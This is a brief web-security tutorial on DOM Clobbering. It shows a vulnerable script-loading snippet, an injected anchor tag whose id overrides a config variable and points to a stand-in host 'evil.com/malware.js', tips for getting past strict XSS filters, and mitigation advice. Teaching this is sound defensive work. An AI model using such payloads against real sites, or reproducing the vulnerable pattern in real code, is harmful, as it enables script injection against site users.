# DOM Clobbering

DOM Clobbering is one of the most bizarre and mind-bending vulnerabilities in web security. It exploits a very weird quirk in how web browsers organize HTML elements.

**The Browser Quirk:**
If an HTML element has an `id` attribute (e.g., `<form id="myForm">`), the browser automatically creates a global JavaScript variable with that exact same name (`window.myForm`). 

**The Exploit:**
DOM Clobbering happens when a hacker injects non-script HTML (like an innocent-looking `<a>` or `<form>` tag) to overwrite (or "clobber") important global variables that the application's JavaScript is relying on.

**The Scenario:**
The developer writes a script that checks for a configuration variable. If it doesn't exist, it defaults to a safe URL:
```javascript
let config = window.someConfig || { url: "safe-script.js" };
let script = document.createElement('script');
script.src = config.url; // Sink
document.body.appendChild(script);
```

The site has an HTML injection flaw that allows the hacker to inject a link, but explicitly blocks `<script>` tags.
The hacker injects: `<a id="someConfig" href="https://evil.com/malware.js">Hack</a>`

**The Clobber:**
Because of the browser quirk, injecting that `<a>` tag with `id="someConfig"` automatically creates a global variable called `window.someConfig`.
When the developer's script runs, it checks `window.someConfig`. It expects it to be empty, but it's not! It finds the hacker's anchor tag. It pulls the `href` attribute (`https://evil.com/malware.js`) and uses it as the URL to load a new script, resulting in full XSS execution.

**Where to Look (Golden Points):**
*   **Strict XSS Filters:** If a site blocks `<script>`, `<img>`, and `onerror` events perfectly, but allows you to inject basic HTML like `<form id="...">` or `<a id="...">`, you can use DOM Clobbering to rewrite the logic of the page and hijack existing scripts.

<br>

# Prevention / Mitigation
*   **Avoid Dangerous Sinks:** The best defense is to avoid using dangerous JavaScript functions (like `innerHTML`, `document.write`, or `eval()`) entirely. Use safer alternatives like `textContent` or `innerText` which treat data purely as text, not code.
*   **Use DOMPurify:** If you absolutely must use a dangerous sink (like rendering rich HTML from user input), pass the input through a robust, heavily tested sanitization library like DOMPurify to strip out malicious scripts before rendering.
*   **Client-Side Context-Aware Encoding:** Ensure that data extracted from a source (like the URL) is properly encoded based on where it is being placed (e.g., URL-encoding if placing it in an `href`, HTML-encoding if placing it in the DOM).
